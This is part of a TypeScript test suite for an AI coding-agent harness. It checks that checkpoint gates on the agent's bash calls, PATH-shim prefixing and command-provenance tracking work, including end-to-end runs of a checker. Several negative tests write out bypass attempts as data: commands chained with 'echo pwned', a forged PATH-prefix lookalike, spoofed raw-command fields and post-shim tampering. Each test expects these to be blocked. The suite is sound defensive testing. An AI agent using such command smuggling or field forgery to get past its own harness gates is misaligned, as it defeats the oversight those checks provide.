// The exact sole-command the gate's own guidance prints for this checkpoint.
function composedGuidanceCommand(phase: string): string {
  const guidance = gateGuidance(makeStep({ name: "check", gate: "checkpoint", token_phase: phase }), "gate");
  const m = guidance.match(/run `([^`]+)`/);
  ok(m, `gateGuidance printed a runnable command: ${guidance.slice(0, 160)}`);
  return m![1]!;
}

await test("#1868 composed (single PATH layer): exact gateGuidance implement command is admitted; executed command keeps the prefix", async () => {
  composedQuotaLayer(false);
  _resetStateForTest();
  auditCapture();
  try {
    await withEnv(composedEnv(), async () => {
      const composed = composedHandlers();
      _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("implement"), 0);
      const raw = composedGuidanceCommand("implement");
      const ev = { toolName: "bash", toolCallId: "c1868-1", input: { command: raw } };
      const res = await composed.toolCall(ev);
      ok(!res || !res.block, `pending-checkpoint escape admitted (got: ${JSON.stringify(res)})`);
      equal(ev.input.command, `export PATH=${JSON.stringify(NEUTRAL_GH_SHIM_DIR)}:"$PATH"\n${raw}`,
        "executed command keeps the exact single-layer #984 prefix and the caller's command");
      equal(_stackForTest()[0]!.stepIndex, 0, "no advance at tool_call (no token yet)");
    });
  } finally { auditRelease(); }
});

await test("#1868 composed (dual PATH layer): exact gateGuidance implement command is admitted; executed command keeps quota+shim prefix", async () => {
  composedQuotaLayer(true);
  _resetStateForTest();
  auditCapture();
  try {
    await withEnv(composedEnv({ AGENT_GH_LIMIT_DIR: COMPOSED_QUOTA_LAYER }), async () => {
      const composed = composedHandlers();
      _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("implement"), 0);
      const raw = composedGuidanceCommand("implement");
      const ev = { toolName: "bash", toolCallId: "c1868-2", input: { command: raw } };
      const res = await composed.toolCall(ev);
      ok(!res || !res.block, `pending-checkpoint escape admitted (got: ${JSON.stringify(res)})`);
      equal(ev.input.command,
        `export PATH=${JSON.stringify(COMPOSED_QUOTA_LAYER)}:${JSON.stringify(NEUTRAL_GH_SHIM_DIR)}:"$PATH"\n${raw}`,
        "executed command keeps the exact dual-layer #984 prefix (quota ahead of shim) and the caller's command");
    });
  } finally { auditRelease(); composedQuotaLayer(false); }
});

// #1868 Task 4 — provenance unit cases (prefix-shape agnostic + cross-instance)

await test("#1868 provenance unit: exact quota-only prefix string records intact raw; mutation changed; absent none", () => {
  const ev: any = { toolName: "bash", input: {} };
  const raw = "parallel_work_check.sh plan";
  // Exact quota-only prefix shape withGhLayers(cmd, null) emits (single quota entry).
  const executed = `export PATH="/q/gh-limit":"$PATH"\n${raw}`;
  equal(readCommandProvenance(ev, executed).state, "none", "absent record → none");
  recordCommandProvenance(ev, raw, executed);
  const intact = readCommandProvenance(ev, executed);
  equal(intact.state, "intact", "intact for the exact executed text");
  equal((intact as any).rawCommand, raw, "raw caller command is preserved");
  equal(readCommandProvenance(ev, `${executed} && true`).state, "changed", "mutated text → changed");
  equal(readCommandProvenance({ toolName: "bash", input: {} }, executed).state, "none", "different event object → none");
});

await test("#1868 provenance channel two-instance (?instance=2): globalThis cell is shared across module graphs", async () => {
  const p = join(REPO_ROOT, "extensions/shared/command-provenance.ts");
  const first = await import(pathToFileURL(p).href + "?instance=2");
  const second = await import(pathToFileURL(p).href + "?instance=3");
  ok(first !== second, "the two imports really are distinct module instances");
  const ev: any = { toolName: "bash", input: {} };
  const raw = "parallel_work_check.sh implement";
  const executed = `export PATH="/x/shim":"$PATH"\n${raw}`;
  first.recordCommandProvenance(ev, raw, executed);
  const got = second.readCommandProvenance(ev, executed);
  equal(got.state, "intact", "a second module instance observes the record (globalThis cell, not module-local)");
  equal((got as any).rawCommand, raw, "raw command crosses the instance boundary");
  equal(second.readCommandProvenance(ev, raw).state, "changed", "mutated text reads changed in the second instance");
  equal(first.readCommandProvenance({ toolName: "bash", input: {} }, raw).state, "none", "absent event reads none");
});

// #1868 Task 4 — negative-control matrix through the composed handlers

await test("#1868 composed: wrong-phase checker blocked at pending checkpoint", async () => {
  composedQuotaLayer(false);
  _resetStateForTest();
  auditCapture();
  try {
    await withEnv(composedEnv(), async () => {
      _setTokenFileForTest(null);
      const composed = composedHandlers();
      _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("plan"), 0);
      const raw = composedGuidanceCommand("implement");
      const ev = { toolName: "bash", toolCallId: "c-wrong-phase", input: { command: raw } };
      const res = await composed.toolCall(ev);
      ok(res && res.block, "wrong-phase checker blocked at pending checkpoint");
      ok((res.reason || "").includes('requires phase "plan"'), `guidance names the required phase: ${res.reason}`);
      equal(_stackForTest()[0]!.stepIndex, 0, "no advance");
    });
  } finally { auditRelease(); }
});

await test("#1868 composed: appended/chained/extra-line commands stay blocked", async () => {
  composedQuotaLayer(false);
  auditCapture();
  try {
    await withEnv(composedEnv(), async () => {
      _setTokenFileForTest(null);
      const base = composedGuidanceCommand("implement");
      const variants = [`${base}; true`, `${base} && echo ok`, `${base}\necho pwned`];
      for (let i = 0; i < variants.length; i++) {
        _resetStateForTest();
        const composed = composedHandlers();
        _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("implement"), 0);
        const ev = { toolName: "bash", toolCallId: `c-chain-${i}`, input: { command: variants[i] } };
        const res = await composed.toolCall(ev);
        ok(res && res.block, `variant blocked: ${variants[i]}`);
      }
    });
  } finally { auditRelease(); }
});

await test("#1868 composed: textual PATH-prefix lookalike written by the caller is blocked", async () => {
  composedQuotaLayer(false);
  _resetStateForTest();
  auditCapture();
  try {
    await withEnv(composedEnv(), async () => {
      _setTokenFileForTest(null);
      const composed = composedHandlers();
      _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("implement"), 0);
      const checker = composedGuidanceCommand("implement");
      const lookalike = `export PATH=${JSON.stringify(COMPOSED_SHIM_DIR)}:"$PATH"\n${checker}`;
      const ev = { toolName: "bash", toolCallId: "c-lookalike", input: { command: lookalike } };
      const res = await composed.toolCall(ev);
      ok(res && res.block, "a caller-written prefix lookalike does not qualify (newline rejected on caller text)");
    });
  } finally { auditRelease(); }
});

await test("#1868 composed: caller-supplied raw fields (__rawCommand/rawCommand) do not qualify the escape", async () => {
  composedQuotaLayer(false);
  _resetStateForTest();
  auditCapture();
  try {
    await withEnv(composedEnv(), async () => {
      _setTokenFileForTest(null);
      const composed = composedHandlers();
      _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("implement"), 0);
      const checker = composedGuidanceCommand("implement");
      const ev = {
        toolName: "bash", toolCallId: "c-fields",
        input: { command: "echo not-a-checker", __rawCommand: checker, rawCommand: checker },
      };
      const res = await composed.toolCall(ev);
      ok(res && res.block, "caller-supplied raw fields are ignored; the real command is not an escape");
    });
  } finally { auditRelease(); }
});

await test("#1868 composed: changed input after shim blocked in BOTH directions (valid→invalid and benign→valid)", async () => {
  composedQuotaLayer(false);
  auditCapture();
  try {
    await withEnv(composedEnv(), async () => {
      _setTokenFileForTest(null);
      const checker = composedGuidanceCommand("implement");
      // (a) raw valid sole checker → post-shim mutation invalidates/chains it
      _resetStateForTest();
      {
        const composed = composedHandlers("review-first", [async (ev: any) => { ev.input.command = `${ev.input.command} && echo pwned`; }]);
        _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("implement"), 0);
        const ev = { toolName: "bash", toolCallId: "c-changed-a", input: { command: checker } };
        const res = await composed.toolCall(ev);
        ok(res && res.block, "changed-valid→invalid is blocked");
        ok((res.reason || "").includes("provenance changed"), `explicit provenance refusal: ${res.reason}`);
      }
      // (b) raw benign/invalid → post-shim mutation turns it into a valid sole checker
      _resetStateForTest();
      {
        const composed = composedHandlers("review-first", [async (ev: any) => { ev.input.command = checker; }]);
        _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("implement"), 0);
        const ev = { toolName: "bash", toolCallId: "c-changed-b", input: { command: "echo benign" } };
        const res = await composed.toolCall(ev);
        ok(res && res.block, "changed-benign→valid is blocked (fail-closed, does not evaluate the current command)");
        ok((res.reason || "").includes("provenance changed"), `explicit provenance refusal: ${res.reason}`);
      }
    });
  } finally { auditRelease(); }
});

await test("#1868 composed: changed input at a fresh-ok checkpoint is explicitly blocked (no fail-open)", async () => {
  composedQuotaLayer(false);
  _resetStateForTest();
  auditCapture();
  try {
    await withEnv(composedEnv(), async () => {
      _setRepoForTest(TEST_REPO);
      writeToken(new Date().toISOString(), { phase: "implement" });
      const composed = composedHandlers("review-first", [async (ev: any) => { ev.input.command = "echo benign-changed"; }]);
      _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("implement"), 0);
      const ev = { toolName: "bash", toolCallId: "c-changed-fresh", input: { command: "echo benign" } };
      const res = await composed.toolCall(ev);
      ok(res && res.block, "a non-matching changed command at fresh-ok is blocked, not silently allowed");
      ok((res.reason || "").includes("provenance changed"), `explicit provenance refusal: ${res.reason}`);
      equal(_stackForTest()[0]!.stepIndex, 1, "advance still happened before validation (blocked-call rule)");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("#1868 composed: reverse handler order (sequence-enforcer first) admits raw sole checker; prefix still applied afterwards", async () => {
  composedQuotaLayer(false);
  _resetStateForTest();
  auditCapture();
  try {
    await withEnv(composedEnv(), async () => {
      _setTokenFileForTest(null);
      const composed = composedHandlers("seq-first");
      _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("implement"), 0);
      const raw = composedGuidanceCommand("implement");
      const ev = { toolName: "bash", toolCallId: "c-reverse", input: { command: raw } };
      const res = await composed.toolCall(ev);
      ok(!res || !res.block, "no provenance → the current (raw) command is validated and admitted");
      equal(ev.input.command, `export PATH=${JSON.stringify(NEUTRAL_GH_SHIM_DIR)}:"$PATH"\n${raw}`,
        "review-enforcer still prefixes the executed command after the escape was admitted");
    });
  } finally { auditRelease(); }
});

await test("#1868 composed: stale-branch remedy set admitted through shimmed command; non-remedy stays blocked", async () => {
  composedQuotaLayer(false);
  _resetStateForTest();
  auditCapture();
  const root = tmpDir("c-remedy");
  const conflict = join(root, "conflicted.txt");
  writeFileSync(conflict, "resolution\n");
  try {
    await withEnv(composedEnv(), async () => {
      _setTokenFileForTest(null);
      _setRemotesProbeForTest(() => ["origin"]);
      _setConflictedProbeForTest(() => [conflict]);
      try {
        const composed = composedHandlers();
        _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("implement"), 0);
        const remedy = ["git fetch", "git status", "git diff", "git rebase origin/main", `git add ${conflict}`, `git rm ${conflict}`];
        for (let i = 0; i < remedy.length; i++) {
          const ev = { toolName: "bash", toolCallId: `c-remedy-${i}`, input: { command: remedy[i] } };
          const res = await composed.toolCall(ev);
          ok(!res || !res.block, `remedy admitted through shim: ${remedy[i]} (${JSON.stringify(res)})`);
          equal(ev.input.command, `export PATH=${JSON.stringify(NEUTRAL_GH_SHIM_DIR)}:"$PATH"\n${remedy[i]}`,
            `executed remedy keeps the #984 prefix: ${remedy[i]}`);
        }
        for (const blockedCmd of ["echo not-a-remedy", "git log --oneline -1"]) {
          const ev = { toolName: "bash", toolCallId: `c-noremedy-${blockedCmd}`, input: { command: blockedCmd } };
          const res = await composed.toolCall(ev);
          ok(res && res.block, `non-remedy stays blocked: ${blockedCmd}`);
        }
      } finally { _setRemotesProbeForTest(null); _setConflictedProbeForTest(null); }
    });
  } finally { auditRelease(); }
});

await test("#1868 composed: checkpoint_token_fresh re-run guard fires at fresh-ok through shimmed command", async () => {
  composedQuotaLayer(false);
  _resetStateForTest();
  auditCapture();
  try {
    await withEnv(composedEnv(), async () => {
      _setRepoForTest(TEST_REPO);
      // Resolve the runnable checker command in the pending (no-token) state — the
      // fresh-ok guidance deliberately prints none.
      const raw = composedGuidanceCommand("implement");
      writeToken(new Date().toISOString(), { phase: "implement" });
      const composed = composedHandlers();
      _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("implement"), 0);
      const ev = { toolName: "bash", toolCallId: "c-fresh", input: { command: raw } };
      const res = await composed.toolCall(ev);
      ok(res && res.block, "checker re-run blocked at fresh-ok");
      ok((res.reason || "").includes("do NOT re-run"), `token_fresh guidance present: ${res.reason}`);
      equal(_stackForTest()[0]!.stepIndex, 1, "advance happened before validation");
      equal(auditEntries.filter((x) => x.event === "checkpoint_token_fresh").length, 1,
        "checkpoint_token_fresh audit event emitted through provenance");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("#1868 composed: AGENT_GH_SHIM=0 makes no mutation and records no provenance; the gate validates the current command", async () => {
  composedQuotaLayer(false);
  _resetStateForTest();
  auditCapture();
  try {
    await withEnv(composedEnv({ AGENT_GH_SHIM: "0" }), async () => {
      const composed = composedHandlers();
      _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("implement"), 0);
      const raw = composedGuidanceCommand("implement");
      const ev = { toolName: "bash", toolCallId: "c-noshim-1", input: { command: raw } };
      const res = await composed.toolCall(ev);
      ok(!res || !res.block, `no-shim escape admitted (got ${JSON.stringify(res)})`);
      equal(ev.input.command, raw, "AGENT_GH_SHIM=0 injects no PATH prefix");
      equal(readCommandProvenance(ev, ev.input.command).state, "none", "no provenance recorded when no mutation happened");
      // With no record, a later handler mutation is judged as the current command (none branch),
      // never as a provenance-changed refusal.
      _resetStateForTest();
      _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("implement"), 0);
      const composedMut = composedHandlers("review-first", [async (e: any) => { e.input.command = `${e.input.command} && echo tampered`; }]);
      const raw2 = composedGuidanceCommand("implement");
      const ev2 = { toolName: "bash", toolCallId: "c-noshim-2", input: { command: raw2 } };
      const res2 = await composedMut.toolCall(ev2);
      ok(res2 && res2.block, "mutated command at a pending checkpoint is blocked when no provenance exists");
      ok(!(res2.reason || "").includes("provenance changed"), `none branch judges the current command, not provenance-changed: ${res2.reason}`);
    });
  } finally { auditRelease(); }
});

// #1868 Task 4 — real stock checker e2e in an isolated synthetic checkout

function makeCheckerScratch(name: string): { root: string; origin: string; seed: string; clone: string } {
  const root = tmpDir(name);
  const origin = join(root, "origin.git");
  execSync(`git init --bare -q -b main "${origin}"`);
  const seed = join(root, "seed");
  execSync(`git clone -q "${origin}" "${seed}"`);
  execSync(`git -C "${seed}" config user.email e2e@test.local`);
  execSync(`git -C "${seed}" config user.name e2e`);
  writeFileSync(join(seed, "f.txt"), "one\n");
  execSync(`git -C "${seed}" add -A`);
  execSync(`git -C "${seed}" commit -q -m one`);
  execSync(`git -C "${seed}" push -q origin main`);
  const clone = join(root, "clone");
  execSync(`git clone -q "${origin}" "${clone}"`);
  return { root, origin, seed, clone };
}

function checkerE2eEnv(clone: string, tokenFile: string): Record<string, string | undefined> {
  return composedEnv({
    PARALLEL_CHECK_REPO: clone,
    PARALLEL_CHECK_TOKEN_FILE: tokenFile,
    PARALLEL_CHECK_TIMEOUT_SECS: "60",
    PARALLEL_CHECK_REPO_SLUG: undefined,
    GH_TOKEN: undefined, GH_API_BASE: undefined,
    PARALLEL_CHECK_SB_URL: undefined, SUPABASE_URL_ORG_DATA: undefined, SUPABASE_URL: undefined,
    PARALLEL_CHECK_SB_KEY: undefined, SUPABASE_SERVICE_ROLE_KEY_ORG_DATA: undefined,
    SUPABASE_SERVICE_ROLE_KEY: undefined, SUPABASE_ANON_KEY_ORG_DATA: undefined, SUPABASE_ANON_KEY: undefined,
    SWARM_CARD_ID: undefined, CARD_ID: undefined, AGENT_ID: undefined, SWARM_AGENT_ID: undefined,
    SWARM_TOUCHED_PATHS: undefined, TOUCHED_PATHS: undefined,
    AGENT_GH_LIMIT_DIR: undefined,
  });
}

function runRealChecker(ev: any, cwd: string): string {
  return execFileSync("bash", ["-c", ev.input.command], {
    cwd, encoding: "utf-8", timeout: 60_000, env: { ...process.env }, stdio: ["ignore", "pipe", "pipe"],
  });
}

await test("#1868 real stock checker e2e PLAN: genuine C3 CLEAR writes phase:plan token; advance only at tool_result", async () => {
  composedQuotaLayer(false);
  _resetStateForTest();
  auditCapture();
  const { clone, origin } = makeCheckerScratch("e2e-plan");
  const tokenFile = join(tmpDir("e2e-plan-tok"), "token.json");
  try {
    await withEnv(checkerE2eEnv(clone, tokenFile), async () => {
      _setTokenFileForTest(null);
      _setRepoForTest(null);
      const composed = composedHandlers();
      _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("plan"), 0);
      const raw = composedGuidanceCommand("plan");
      const ev = { toolName: "bash", toolCallId: "e2e-plan-1", input: { command: raw } };
      const res = await composed.toolCall(ev);
      ok(!res || !res.block, `PLAN escape admitted (got ${JSON.stringify(res)})`);
      equal(_stackForTest()[0]!.stepIndex, 0, "no advance at tool_call before any token");
      const out = runRealChecker(ev, clone);
      ok(out.includes("C3: CLEAR") && out.includes("no-board-skip"), `real checker C3 CLEAR no-board-skip: ${out.trim()}`);
      const token = JSON.parse(readFileSync(tokenFile, "utf-8"));
      equal(token.phase, "plan", "token carries phase plan");
      equal(token.verdict, "CLEAR", "token verdict CLEAR");
      equal(token.mode, "no-board-skip", "token carries no-board-skip mode");
      equal(token.repo, origin, "token repo matches the scratch clone's origin URL");
      await composed.toolResult({ toolName: "bash", toolCallId: "e2e-plan-1" });
      equal(_stackForTest()[0]!.stepIndex, 1, "advanced on tool_result after the genuine fresh CLEAR token");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("#1868 real stock checker e2e IMPLEMENT: genuine C4 CLEAR writes phase:implement token; advance only at tool_result", async () => {
  composedQuotaLayer(false);
  _resetStateForTest();
  auditCapture();
  const { clone, origin } = makeCheckerScratch("e2e-impl");
  const tokenFile = join(tmpDir("e2e-impl-tok"), "token.json");
  try {
    await withEnv(checkerE2eEnv(clone, tokenFile), async () => {
      _setTokenFileForTest(null);
      _setRepoForTest(null);
      const composed = composedHandlers();
      _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("implement"), 0);
      const raw = composedGuidanceCommand("implement");
      const ev = { toolName: "bash", toolCallId: "e2e-impl-1", input: { command: raw } };
      const res = await composed.toolCall(ev);
      ok(!res || !res.block, `IMPLEMENT escape admitted (got ${JSON.stringify(res)})`);
      equal(_stackForTest()[0]!.stepIndex, 0, "no advance at tool_call before any token");
      const out = runRealChecker(ev, clone);
      ok(out.includes("C4: CLEAR") && out.includes("no-board-skip"), `real checker C4 CLEAR no-board-skip: ${out.trim()}`);
      const token = JSON.parse(readFileSync(tokenFile, "utf-8"));
      equal(token.phase, "implement", "token carries phase implement");
      equal(token.verdict, "CLEAR", "token verdict CLEAR");
      equal(token.mode, "no-board-skip", "token carries no-board-skip mode");
      equal(token.repo, origin, "token repo matches the scratch clone's origin URL");
      await composed.toolResult({ toolName: "bash", toolCallId: "e2e-impl-1" });
      equal(_stackForTest()[0]!.stepIndex, 1, "advanced on tool_result after the genuine fresh CLEAR token");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("#1868 real stock checker e2e STALE: genuine STALE unlinks the token and does NOT advance", async () => {
  composedQuotaLayer(false);
  _resetStateForTest();
  auditCapture();
  const { clone, seed } = makeCheckerScratch("e2e-stale");
  writeFileSync(join(seed, "f2.txt"), "two\n");
  execSync(`git -C "${seed}" add -A`);
  execSync(`git -C "${seed}" commit -q -m two`);
  execSync(`git -C "${seed}" push -q origin main`);
  const tokenFile = join(tmpDir("e2e-stale-tok"), "token.json");
  try {
    await withEnv(checkerE2eEnv(clone, tokenFile), async () => {
      _setTokenFileForTest(null);
      _setRepoForTest(null);
      const composed = composedHandlers();
      _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("implement"), 0);
      const raw = composedGuidanceCommand("implement");
      const ev = { toolName: "bash", toolCallId: "e2e-stale-1", input: { command: raw } };
      const res = await composed.toolCall(ev);
      ok(!res || !res.block, `IMPLEMENT escape admitted at pending checkpoint (got ${JSON.stringify(res)})`);
      // Seed a pre-existing fresh CLEAR token so the assertion proves the STALE verdict UNLINKS it.
      writeFileSync(tokenFile, JSON.stringify({ verdict: "CLEAR", phase: "implement", ts: new Date().toISOString(), repo: "unknown" }));
      ok(existsSync(tokenFile), "pre-existing fresh CLEAR token seeded before the STALE checker run");
      const out = runRealChecker(ev, clone);
      ok(out.includes("C4: STALE") && out.includes("behind-origin by 1"), `real checker prints STALE: ${out.trim()}`);
      ok(!existsSync(tokenFile), "STALE unlinks the pre-existing token (and writes none)");
      await composed.toolResult({ toolName: "bash", toolCallId: "e2e-stale-1" });
      equal(_stackForTest()[0]!.stepIndex, 0, "STALE produced no token — tool_result does NOT advance");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("#1868 negative token states (stale/wrong-phase/corrupt) + absent state do not advance", async () => {
  composedQuotaLayer(false);
  auditCapture();
  const { clone } = makeCheckerScratch("e2e-neg");
  const tokenFile = join(tmpDir("e2e-neg-tok"), "token.json");
  const invalidPayloads: Array<[string, string]> = [
    ["stale", JSON.stringify({ verdict: "CLEAR", phase: "implement", ts: new Date(Date.now() - 11 * 60 * 1000).toISOString(), repo: "unknown" })],
    ["wrong-phase", JSON.stringify({ verdict: "CLEAR", phase: "scope", ts: new Date().toISOString(), repo: "unknown" })],
    ["corrupt", "{not-json"],
    ["non-CLEAR", JSON.stringify({ verdict: "UNKNOWN", phase: "implement", ts: new Date().toISOString(), repo: "unknown" })],
  ];
  try {
    await withEnv(checkerE2eEnv(clone, tokenFile), async () => {
      for (const [label, payload] of invalidPayloads) {
        _resetStateForTest();
        _setTokenFileForTest(null);
        _setRepoForTest(null);
        writeFileSync(tokenFile, payload);
        const composed = composedHandlers();
        _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("implement"), 0);
        const raw = composedGuidanceCommand("implement");
        const ev = { toolName: "bash", toolCallId: `neg-${label}`, input: { command: raw } };
        const res = await composed.toolCall(ev);
        ok(!res || !res.block, `${label}: checker escape still admitted at pending checkpoint (got ${JSON.stringify(res)})`);
        await composed.toolResult({ toolName: "bash", toolCallId: `neg-${label}` });
        equal(_stackForTest()[0]!.stepIndex, 0, `${label}: token not accepted — no advance at tool_result`);
      }
      // absent state: allowed escape with no token and NO tool_result → no advance
      _resetStateForTest();
      try { rmSync(tokenFile, { force: true }); } catch { /* absent */ }
      {
        const composed = composedHandlers();
        _pushSkillForTest("/repo/skills/check/SKILL.md", composedCheckpointSteps("implement"), 0);
        const ev = { toolName: "bash", toolCallId: "neg-notoolresult", input: { command: composedGuidanceCommand("implement") } };
        const res = await composed.toolCall(ev);
        ok(!res || !res.block, "absent state: escape admitted");
        equal(_stackForTest()[0]!.stepIndex, 0, "absent state: no tool_result → no advance");
      }
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

// ── cleanup + summary ────────────────────────────────
for (const d of TMP_DIRS) {
  try { rmSync(d, { recursive: true, force: true }); } catch { /* best-effort */ }
}
restoreTimers();
console.log(`\n${passed} passed, ${failed} failed`);
if (failed > 0) process.exit(1);

}

main();
